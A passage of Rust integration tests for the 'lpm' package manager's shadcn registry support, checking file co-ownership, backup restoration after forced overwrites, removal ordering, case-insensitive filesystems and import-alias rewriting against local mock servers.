    btn_version.store(3, Ordering::SeqCst);
    lpm(&p1)
        .args([
            "add",
            "@t/button",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert_eq!(
        p1.read_file("src/components/ui/button.tsx"),
        "export const Button = 3;\n"
    );
    lpm(&p1).args(["remove", "@t/button"]).assert().success();
    assert!(
        p1.file_exists("src/components/ui/button.tsx"),
        "button.tsx must stay while @t/par still requires it"
    );
    lpm(&p1).args(["remove", "@t/par"]).assert().success();
    assert!(
        !p1.file_exists("src/components/ui/button.tsx"),
        "removing last co-owner must delete unmodified updated button.tsx"
    );
    assert!(!p1.file_exists("src/components/ui/icon.tsx"));

    // 2. Overwrite + Create co-owner + 3rd Overwrite successor: removing the
    //    Create co-owner must NOT destroy C's backup, and removing A before B
    //    must hand off A's backup to B so removing all restores user original.
    btn_version.store(1, Ordering::SeqCst);
    let p2 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p2,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    p2.write_file("src/components/ui/button.tsx", "// USER ORIGINAL\n");
    lpm(&p2)
        .args([
            "add",
            "@t/par",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p2)
        .args([
            "add",
            "@t/button",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p2)
        .args([
            "add",
            "@t/other-btn",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert_eq!(
        p2.read_file("src/components/ui/button.tsx"),
        "export const Button = 999;\n"
    );
    // Remove `@t/par` (transitive Overwrite owner) first -> hands off backup to `@t/button`,
    // preserves `@t/other-btn`'s backup of v1, and leaves zero zombie transitive records.
    lpm(&p2).args(["remove", "@t/par"]).assert().success();
    // Remove `@t/other-btn` -> restores v1 for `@t/button`.
    lpm(&p2).args(["remove", "@t/other-btn"]).assert().success();
    assert_eq!(
        p2.read_file("src/components/ui/button.tsx"),
        "export const Button = 1;\n"
    );
    // Remove `@t/button` -> restores USER ORIGINAL and cascades `icon.tsx`.
    lpm(&p2).args(["remove", "@t/button"]).assert().success();
    assert_eq!(
        p2.read_file("src/components/ui/button.tsx"),
        "// USER ORIGINAL\n"
    );
    assert!(!p2.file_exists("src/components/ui/icon.tsx"));
    assert!(!p2.file_exists("lpm-sources.json"));

    // 3. In-graph update where Overwrite owner `owner-a` drops `button.tsx`
    //    while Create co-owner `@t/button` keeps it must hand off the backup.
    let p3 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p3,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    p3.write_file("src/components/ui/button.tsx", "// USER ORIGINAL 3\n");
    lpm(&p3)
        .args([
            "add",
            "@t/owner-a",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p3)
        .args([
            "add",
            "@t/button",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    drop_a_files.store(1, Ordering::SeqCst);
    lpm(&p3)
        .args([
            "add",
            "@t/owner-a",
            "@t/button",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p3).args(["remove", "@t/owner-a"]).assert().success();
    lpm(&p3).args(["remove", "@t/button"]).assert().success();
    assert_eq!(
        p3.read_file("src/components/ui/button.tsx"),
        "// USER ORIGINAL 3\n",
        "original backup must transfer to co-owner when Overwrite owner drops file in graph update"
    );

    // 4. Batch re-key (`add @t/par` -> `add @t/par @t/button`) must not leave
    //    an orphaned transitive URL record blocking cleanup.
    let p4 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p4,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    lpm(&p4)
        .args(["add", "@t/par", "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    lpm(&p4)
        .args([
            "add",
            "@t/par",
            "@t/button",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p4).args(["remove", "@t/par"]).assert().success();
    lpm(&p4).args(["remove", "@t/button"]).assert().success();
    assert!(
        !p4.file_exists("src/components/ui/button.tsx"),
        "batch re-key must not orphan transitive URL record"
    );
    assert!(!p4.file_exists("src/components/ui/icon.tsx"));
    assert!(!p4.file_exists("lpm-sources.json"));

    // 5. Case-insensitive filesystem co-ownership (`button.tsx` vs `Button.tsx`
    //    with identical bytes): removing the first owner must preserve the file
    //    until the second owner is also removed.
    Mock::given(method("GET"))
        .and(path("/r/case-btn.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "case-btn",
            "type": "registry:ui",
            "files": [{
                "path": "ui/Button.tsx",
                "type": "registry:ui",
                "content": "export const Button = 1;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;
    let p5 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    p5.write_file("probe-case.txt", "x");
    let case_insensitive = p5.file_exists("PROBE-CASE.TXT");
    let _ = std::fs::remove_file(p5.path().join("probe-case.txt"));
    if case_insensitive {
        write_shadcn_project_configs(
            &p5,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        lpm(&p5)
            .args([
                "add",
                "@t/button",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        lpm(&p5)
            .args([
                "add",
                "@t/case-btn",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        lpm(&p5).args(["remove", "@t/button"]).assert().success();
        assert!(
            p5.file_exists("src/components/ui/button.tsx"),
            "case-insensitive co-owner must keep button.tsx alive after removing first owner"
        );
        lpm(&p5).args(["remove", "@t/case-btn"]).assert().success();
        assert!(
            !p5.file_exists("src/components/ui/button.tsx"),
            "removing second case-insensitive co-owner must delete button.tsx"
        );
    }
}

#[tokio::test]
async fn shadcn_dual_slot_cross_slot_move_and_wildcard_scoped_barrels_and_utils_extensions() {
    use std::sync::Arc;
    use std::sync::atomic::{AtomicUsize, Ordering};

    let shadcn_server = MockServer::start().await;
    let dual_ver = Arc::new(AtomicUsize::new(1));
    let dual_ver_clone = Arc::clone(&dual_ver);

    Mock::given(method("GET"))
        .and(path("/r/dual-shared.json"))
        .respond_with(move |_req: &wiremock::Request| {
            let v = dual_ver_clone.load(Ordering::SeqCst);
            let card_target = if v == 1 {
                "@components/sub/card.tsx"
            } else {
                "@ui/card.tsx"
            };
            ResponseTemplate::new(200).set_body_json(json!({
                "name": "dual-shared",
                "type": "registry:block",
                "files": [
                    {
                        "path": "components/sub/card.tsx",
                        "type": "registry:component",
                        "target": card_target,
                        "content": format!("export const Card = {v};\n")
                    },
                    {
                        "path": "ui/anchor.tsx",
                        "type": "registry:ui",
                        "target": "@ui/anchor.tsx",
                        "content": "export const Anchor = 1;\n"
                    }
                ]
            }))
        })
        .mount(&shadcn_server)
        .await;

    Mock::given(method("GET"))
        .and(path("/r/dual-par.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "dual-par",
            "type": "registry:ui",
            "registryDependencies": ["@t/dual-shared"],
            "files": [{
                "path": "ui/dual-par.tsx",
                "type": "registry:ui",
                "content": "export const DualPar = 1;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;

    Mock::given(method("GET"))
        .and(path("/r/scoped-barrels.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "scoped-barrels",
            "type": "registry:block",
            "files": [
                { "path": "ui/index.tsx", "type": "registry:ui", "content": "export const UiIdx = 1;\n" },
                { "path": "lib/utils.ts", "type": "registry:lib", "content": "export const FileU = 1;\n" },
                { "path": "lib/utils.mts", "type": "registry:lib", "content": "export const MtsU = 1;\n" },
                { "path": "lib/utils/index.ts", "type": "registry:lib", "content": "export const DirU = 1;\n" },
                {
                    "path": "ui/caller.tsx",
                    "type": "registry:ui",
                    "content": "import { UiIdx } from \"@/components/ui\";\nimport { FileU } from \"@/lib/utils.js\";\nimport { MtsU } from \"@/lib/utils.mjs\";\nimport { DirU } from \"@/lib/utils/index.js\";\nimport { ExtUi } from \"@/registry/acme/ui\";\nexport const C = [UiIdx, FileU, MtsU, DirU, ExtUi];\n"
                }
            ]
        })))
        .mount(&shadcn_server)
        .await;

    Mock::given(method("GET"))
        .and(path("/r/ext-wildcard-utils.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "ext-wildcard-utils",
            "type": "registry:block",
            "files": [
                { "path": "lib/utils/index.ts", "type": "registry:lib", "content": "export const DirU = 1;\n" },
                {
                    "path": "ui/caller.tsx",
                    "type": "registry:ui",
                    "content": "import { DirU } from \"@/lib/utils\";\nimport { ExtUi } from \"@/components/ui\";\nimport { RegUi } from \"@/registry/acme/ui\";\nexport const C = [DirU, ExtUi, RegUi];\n"
                }
            ]
        })))
        .mount(&shadcn_server)
        .await;

    // 1. Dual-slot `@components/sub/card.tsx` -> `@ui/card.tsx` when both
    //    `components` and `ui` are remembered in `slotPaths`.
    let p1 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p1,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    lpm(&p1)
        .args([
            "add",
            "@t/dual-par",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert!(p1.file_exists("src/components/sub/card.tsx"));
    assert!(p1.file_exists("src/components/ui/anchor.tsx"));
    dual_ver.store(2, Ordering::SeqCst);
    lpm(&p1)
        .args([
            "add",
            "@t/dual-shared",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert_eq!(
        p1.read_file("src/components/ui/card.tsx"),
        "export const Card = 2;\n"
    );
    assert!(!p1.file_exists("src/components/sub/card.tsx"));

    // 2. Scoped wildcard-only `@acme/ui/*` + `aliases.utils = "~/lib/utils/index.js"`.
    let p2 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    p2.write_file(
        "tsconfig.json",
        r#"{ "compilerOptions": { "paths": { "~/*": ["./src/*"], "@acme/ui/*": ["./src/components/ui/*"] } } }"#,
    );
    p2.write_file(
        "components.json",
        &serde_json::to_string_pretty(&json!({
            "style": "new-york",
            "aliases": {
                "components": "~/components",
                "ui": "@acme/ui",
                "utils": "~/lib/utils/index.js",
                "lib": "~/lib",
                "hooks": "~/hooks"
            },
            "registries": { "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }
        }))
        .unwrap(),
    );
    lpm(&p2)
        .args([
            "add",
            "@t/scoped-barrels",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    let c2 = p2.read_file("src/components/ui/caller.tsx");
    assert!(
        c2.contains(r#"UiIdx } from "@acme/ui/index""#),
        "scoped wildcard @acme/ui/* must emit @acme/ui/index: {c2}"
    );
    assert!(
        c2.contains(r#"FileU } from "~/lib/utils.js""#),
        "lib/utils.ts must not collapse into ~/lib/utils/index.js: {c2}"
    );
    assert!(
        c2.contains(r#"MtsU } from "~/lib/utils.mjs""#),
        "lib/utils.mts must keep ~/lib/utils.mjs: {c2}"
    );
    assert!(
        c2.contains(r#"DirU } from "~/lib/utils/index.js""#),
        "lib/utils/index.ts must resolve to ~/lib/utils/index.js: {c2}"
    );
    assert!(
        c2.contains(r#"ExtUi } from "@acme/ui/index""#),
        "external @/registry/acme/ui barrel must emit @acme/ui/index: {c2}"
    );

    // 3. Exact `@utils -> ./src/lib/utils.ts` must NOT hijack `lib/utils.mts`
    //    imported as `@/lib/utils.mjs`.
    let p3 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    p3.write_file(
        "tsconfig.json",
        r#"{ "compilerOptions": { "paths": { "~/*": ["./src/*"], "@utils": ["./src/lib/utils.ts"] } } }"#,
    );
    p3.write_file(
        "components.json",
        &serde_json::to_string_pretty(&json!({
            "style": "new-york",
            "aliases": {
                "components": "~/components",
                "ui": "~/components/ui",
                "utils": "@utils",
                "lib": "~/lib",
                "hooks": "~/hooks"
            },
            "registries": { "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }
        }))
        .unwrap(),
    );
    lpm(&p3)
        .args([
            "add",
            "@t/scoped-barrels",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    let c3 = p3.read_file("src/components/ui/caller.tsx");
    assert!(
        c3.contains(r#"FileU } from "@utils""#),
        "lib/utils.ts should map to exact @utils: {c3}"
    );
    assert!(
        c3.contains(r#"MtsU } from "~/lib/utils.mjs""#),
        "exact @utils -> utils.ts must not hijack lib/utils.mts: {c3}"
    );

    // 4. Wildcard-only `@ui/*` and `@utils/*` must emit `/index` for both
    //    in-graph `lib/utils/index.ts` and external `@/components/ui` barrels.
    let p4 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    p4.write_file(
        "tsconfig.json",
        r#"{ "compilerOptions": { "paths": { "~/*": ["./src/*"], "@ui/*": ["./src/components/ui/*"], "@utils/*": ["./src/lib/utils/*"] } } }"#,
    );
    p4.write_file(
        "components.json",
        &serde_json::to_string_pretty(&json!({
            "style": "new-york",
            "aliases": {
                "components": "~/components",
                "ui": "@ui",
                "utils": "@utils",
                "lib": "~/lib",
                "hooks": "~/hooks"
            },
            "registries": { "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }
        }))
        .unwrap(),
    );
    lpm(&p4)
        .args([
            "add",
            "@t/ext-wildcard-utils",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    let c4 = p4.read_file("src/components/ui/caller.tsx");
    assert!(
        c4.contains(r#"DirU } from "@utils/index""#),
        "wildcard-only @utils/* must emit @utils/index: {c4}"
    );
    assert!(
        c4.contains(r#"ExtUi } from "@ui/index""#),
        "external @/components/ui under @ui/* must emit @ui/index: {c4}"
    );
    assert!(
        c4.contains(r#"RegUi } from "@ui/index""#),
        "external @/registry/acme/ui under @ui/* must emit @ui/index: {c4}"
    );
}

#[tokio::test]
async fn shadcn_same_bytes_force_overwrites_and_unchanged_heal_preserve_overwrite_chains() {
    use std::sync::Arc;
    use std::sync::atomic::{AtomicUsize, Ordering};

    let shadcn_server = MockServer::start().await;
    let a_ver = Arc::new(AtomicUsize::new(1));
    let a_ver_clone = Arc::clone(&a_ver);

    Mock::given(method("GET"))
        .and(path("/r/same-a.json"))
        .respond_with(move |_req: &wiremock::Request| {
            let v = a_ver_clone.load(Ordering::SeqCst);
            ResponseTemplate::new(200).set_body_json(json!({
                "name": "same-a",
                "type": "registry:ui",
                "files": [{
                    "path": "ui/card.tsx",
                    "type": "registry:ui",
                    "content": format!("export const Card = {v};\n")
                }]
            }))
        })
        .mount(&shadcn_server)
        .await;

    Mock::given(method("GET"))
        .and(path("/r/same-b.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "same-b",
            "type": "registry:ui",
            "files": [{
                "path": "ui/card.tsx",
                "type": "registry:ui",
                "content": "export const Card = 1;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;

    Mock::given(method("GET"))
        .and(path("/r/diff-b.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "diff-b",
            "type": "registry:ui",
            "files": [{
                "path": "ui/card.tsx",
                "type": "registry:ui",
                "content": "export const Card = 2;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;

    Mock::given(method("GET"))
        .and(path("/r/variant.json"))
        .respond_with(|req: &wiremock::Request| {
            let v = req
                .url
                .query_pairs()
                .find(|(k, _)| k == "v")
                .map_or_else(|| "1".to_string(), |(_, val)| val.into_owned());
            ResponseTemplate::new(200).set_body_json(json!({
                "name": "variant",
                "type": "registry:ui",
                "files": [{
                    "path": "ui/variant.tsx",
                    "type": "registry:ui",
                    "content": format!("export const Variant = {v};\n")
                }]
            }))
        })
        .mount(&shadcn_server)
        .await;

    // 1. Overwrite + identical-bytes `--force` Overwrite: both removal orders
    //    must cleanly restore USER ORIGINAL with empty state.
    for remove_order in [["@t/same-a", "@t/same-b"], ["@t/same-b", "@t/same-a"]] {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file("src/components/ui/card.tsx", "// USER ORIGINAL\n");
        lpm(&p)
            .args([
                "add",
                "@t/same-a",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        lpm(&p)
            .args([
                "add",
                "@t/same-b",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        lpm(&p).args(["remove", remove_order[0]]).assert().success();
        lpm(&p).args(["remove", remove_order[1]]).assert().success();
        assert_eq!(
            p.read_file("src/components/ui/card.tsx"),
            "// USER ORIGINAL\n",
            "order {remove_order:?} must restore USER ORIGINAL"
        );
        assert!(
            !p.file_exists("lpm-sources.json"),
            "order {remove_order:?} must leave empty state"
        );
    }

    // 2. Create + identical-bytes `--force` Overwrite: both removal orders
    //    must delete card.tsx cleanly without leaving an untracked copy.
    for remove_order in [["@t/same-a", "@t/same-b"], ["@t/same-b", "@t/same-a"]] {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        lpm(&p)
            .args([
                "add",
                "@t/same-a",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        lpm(&p)
            .args([
                "add",
                "@t/same-b",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        lpm(&p).args(["remove", remove_order[0]]).assert().success();
        lpm(&p).args(["remove", remove_order[1]]).assert().success();
        assert!(
            !p.file_exists("src/components/ui/card.tsx"),
            "order {remove_order:?} must delete card.tsx"
        );
        assert!(!p.file_exists("lpm-sources.json"));
    }

    // 3. `Unchanged` self-heal must NOT sever an overwrite chain when `a`
    //    updates to match successor `b`'s bytes (`Create -> Overwrite` and
    //    `Overwrite -> Overwrite`).
    for with_user_orig in [false, true] {
        a_ver.store(1, Ordering::SeqCst);
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        if with_user_orig {
            p.write_file("src/components/ui/card.tsx", "// USER ORIG HEAL\n");
            lpm(&p)
                .args([
                    "add",
                    "@t/same-a",
                    "--force",
                    "--yes",
                    "--no-install-deps",
                    "--no-skills",
                ])
                .assert()
                .success();
        } else {
            lpm(&p)
                .args([
                    "add",
                    "@t/same-a",
                    "--yes",
                    "--no-install-deps",
                    "--no-skills",
                ])
                .assert()
                .success();
        }
        lpm(&p)
            .args([
                "add",
                "@t/diff-b",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        // Upstream `same-a` now emits Card = 2 (matching `diff-b` on disk).
        a_ver.store(2, Ordering::SeqCst);
        lpm(&p)
            .args([
                "add",
                "@t/same-a",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        lpm(&p).args(["remove", "@t/same-a"]).assert().success();
        lpm(&p).args(["remove", "@t/diff-b"]).assert().success();
        if with_user_orig {
            assert_eq!(
                p.read_file("src/components/ui/card.tsx"),
                "// USER ORIG HEAL\n"
            );
        } else {
            assert!(!p.file_exists("src/components/ui/card.tsx"));
        }
        assert!(!p.file_exists("lpm-sources.json"));
    }

    // 4. Distinct namespaces `@one/variant` (`?v=1`) and `@two/variant` (`?v=2`)
    //    must NOT silently overwrite each other without `--force`.
    let p4 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p4,
        json!({
            "@one": format!("{}/r/{{name}}.json?v=1", shadcn_server.uri()),
            "@two": format!("{}/r/{{name}}.json?v=2", shadcn_server.uri())
        }),
    );
    lpm(&p4)
        .args([
            "add",
            "@one/variant",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p4)
        .args([
            "add",
            "@two/variant",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert_eq!(
        p4.read_file("src/components/ui/variant.tsx"),
        "export const Variant = 1;\n",
        "distinct namespace @two/variant must not silently overwrite @one/variant without --force"
    );
}

#[tokio::test]
async fn shadcn_orphan_cleanup_and_in_graph_handoff_preserve_backups_dependencies_and_case_renames()
{
    use std::sync::Arc;
    use std::sync::atomic::{AtomicUsize, Ordering};

    let npm_mock = MockRegistry::start().await;
    let dep_tarball = crate::support::mock_registry::make_tarball("orphan-helper", "1.0.0");
    npm_mock
        .with_package("orphan-helper", "1.0.0", &dep_tarball)
        .await;

    let shadcn_server = MockServer::start().await;
    let drop_dep = Arc::new(AtomicUsize::new(0));
    let drop_dep_clone = Arc::clone(&drop_dep);
    let drop_a_graph = Arc::new(AtomicUsize::new(0));
    let drop_a_graph_clone = Arc::clone(&drop_a_graph);
    let b_case_ver = Arc::new(AtomicUsize::new(1));
    let b_case_ver_clone = Arc::clone(&b_case_ver);
    let drift_ver = Arc::new(AtomicUsize::new(1));
    let drift_ver_clone = Arc::clone(&drift_ver);

    Mock::given(method("GET"))
        .and(path("/r/dep-btn.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "dep-btn",
            "type": "registry:ui",
            "dependencies": ["orphan-helper@^1.0.0"],
            "files": [{
                "path": "ui/button.tsx",
                "type": "registry:ui",
                "content": "export const Button = 1;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;

    let dep_btn_url = format!("{}/r/dep-btn.json", shadcn_server.uri());
    Mock::given(method("GET"))
        .and(path("/r/par.json"))
        .respond_with(move |_req: &wiremock::Request| {
            let deps = if drop_dep_clone.load(Ordering::SeqCst) > 0 {
                json!([])
            } else {
                json!([dep_btn_url])
            };
            ResponseTemplate::new(200).set_body_json(json!({
                "name": "par",
                "type": "registry:ui",
                "registryDependencies": deps,
                "files": [{
                    "path": "ui/par.tsx",
                    "type": "registry:ui",
                    "content": "export const Par = 1;\n"
                }]
            }))
        })
        .mount(&shadcn_server)
        .await;

    Mock::given(method("GET"))
        .and(path("/r/other-btn.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "other-btn",
            "type": "registry:ui",
            "files": [{
                "path": "ui/button.tsx",
                "type": "registry:ui",
                "content": "export const Button = 2;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;

    Mock::given(method("GET"))
        .and(path("/r/graph-a.json"))
        .respond_with(move |_req: &wiremock::Request| {
            let files = if drop_a_graph_clone.load(Ordering::SeqCst) > 0 {
                json!([{
                    "path": "ui/ga.tsx",
                    "type": "registry:ui",
                    "content": "export const GA = 2;\n"
                }])
            } else {
                json!([
                    {
                        "path": "ui/ga.tsx",
                        "type": "registry:ui",
                        "content": "export const GA = 1;\n"
                    },
                    {
                        "path": "ui/button.tsx",
                        "type": "registry:ui",
                        "content": "export const Button = 1;\n"
                    }
                ])
            };
            ResponseTemplate::new(200).set_body_json(json!({
                "name": "graph-a",
                "type": "registry:ui",
                "files": files
            }))
        })
        .mount(&shadcn_server)
        .await;

    Mock::given(method("GET"))
        .and(path("/r/graph-b.json"))
        .respond_with(move |_req: &wiremock::Request| {
            let file_path = if b_case_ver_clone.load(Ordering::SeqCst) > 1 {
                "ui/Button.tsx"
            } else {
                "ui/button.tsx"
            };
            ResponseTemplate::new(200).set_body_json(json!({
                "name": "graph-b",
                "type": "registry:ui",
                "files": [{
                    "path": file_path,
                    "type": "registry:ui",
                    "content": "export const Button = 1;\n"
                }]
            }))
        })
        .mount(&shadcn_server)
        .await;

    Mock::given(method("GET"))
        .and(path("/r/drift-btn.json"))
        .respond_with(move |_req: &wiremock::Request| {
            let v = drift_ver_clone.load(Ordering::SeqCst);
            ResponseTemplate::new(200).set_body_json(json!({
                "name": "drift-btn",
                "type": "registry:ui",
                "files": [{
                    "path": "ui/drift.tsx",
                    "type": "registry:ui",
                    "content": format!("export const Drift = {v};\n")
                }]
            }))
        })
        .mount(&shadcn_server)
        .await;

    // 1. Orphan cleanup with `Overwrite -> Overwrite` successor must promote
    //    USER ORIGINAL onto `other-btn` instead of stranding the backup.
    let p1 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p1,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    p1.write_file("src/components/ui/button.tsx", "// USER ORIG ORPHAN\n");
    lpm(&p1)
        .args([
            "add",
            "@t/par",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p1)
        .args([
            "add",
            "@t/other-btn",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    drop_dep.store(1, Ordering::SeqCst);
    lpm(&p1)
        .args(["add", "@t/par", "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    lpm(&p1).args(["remove", "@t/other-btn"]).assert().success();
    lpm(&p1).args(["remove", "@t/par"]).assert().success();
    assert_eq!(
        p1.read_file("src/components/ui/button.tsx"),
        "// USER ORIG ORPHAN\n",
        "orphan cleanup must promote USER ORIGINAL onto Overwrite successor"
    );
    assert!(!p1.file_exists("lpm-sources.json"));

    // 2. Orphan cleanup transfers `inserted: true` npm dependency ownership on
    //    batch re-key (`add @t/par` -> `add @t/par @t/dep-btn` -> remove both).
    drop_dep.store(0, Ordering::SeqCst);
    let p2 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p2,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    lpm_with_registry(&p2, &npm_mock.url())
        .args(["add", "@t/par", "--yes", "--no-skills"])
        .assert()
        .success();
    lpm_with_registry(&p2, &npm_mock.url())
        .args(["add", "@t/par", "@t/dep-btn", "--yes", "--no-skills"])
        .assert()
        .success();
    lpm(&p2).args(["remove", "@t/par"]).assert().success();
    lpm(&p2).args(["remove", "@t/dep-btn"]).assert().success();
    let pkg_json: serde_json::Value = serde_json::from_str(&p2.read_file("package.json")).unwrap();
    assert!(
        pkg_json
            .get("dependencies")
            .and_then(|d| d.get("orphan-helper"))
            .is_none(),
        "orphan-helper must be removed from package.json after removing both packages: {pkg_json}"
    );

    // 3. In-graph update where `graph-a` (`Overwrite`) drops `button.tsx` while
    //    `other-btn` (`Overwrite` successor) keeps it must promote USER ORIGINAL.
    drop_a_graph.store(0, Ordering::SeqCst);
    let p3 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p3,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    p3.write_file("src/components/ui/button.tsx", "// USER ORIG GRAPH\n");
    lpm(&p3)
        .args([
            "add",
            "@t/graph-a",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p3)
        .args([
            "add",
            "@t/other-btn",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    drop_a_graph.store(1, Ordering::SeqCst);
    lpm(&p3)
        .args([
            "add",
            "@t/graph-a",
            "@t/other-btn",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p3).args(["remove", "@t/graph-a"]).assert().success();
    lpm(&p3).args(["remove", "@t/other-btn"]).assert().success();
    assert_eq!(
        p3.read_file("src/components/ui/button.tsx"),
        "// USER ORIG GRAPH\n"
    );

    // 4. Case-insensitive FS checks:
    //    (a) in-graph backup handoff when surviving `Create` co-owner renames `button.tsx -> Button.tsx`
    //    (b) local case-only rename (`SameFileAlreadyRenamed`) syncs peer's manifest path key.
    let probe = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    probe.write_file("probe-case.txt", "x");
    let case_insensitive = probe.file_exists("PROBE-CASE.TXT");
    if case_insensitive {
        drop_a_graph.store(0, Ordering::SeqCst);
        b_case_ver.store(1, Ordering::SeqCst);
        let p4 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p4,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p4.write_file("src/components/ui/button.tsx", "// USER ORIG CASE\n");
        lpm(&p4)
            .args([
                "add",
                "@t/graph-a",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        lpm(&p4)
            .args([
                "add",
                "@t/graph-b",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        drop_a_graph.store(1, Ordering::SeqCst);
        b_case_ver.store(2, Ordering::SeqCst);
        lpm(&p4)
            .args([
                "add",
                "@t/graph-a",
                "@t/graph-b",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        lpm(&p4).args(["remove", "@t/graph-a"]).assert().success();
        lpm(&p4).args(["remove", "@t/graph-b"]).assert().success();
        assert_eq!(
            p4.read_file("src/components/ui/Button.tsx"),
            "// USER ORIG CASE\n",
            "case-only rename on surviving co-owner must still restore USER ORIGINAL"
        );

        // Local rename `button.tsx -> Button.tsx` then update `@t/graph-b` to `Button.tsx`
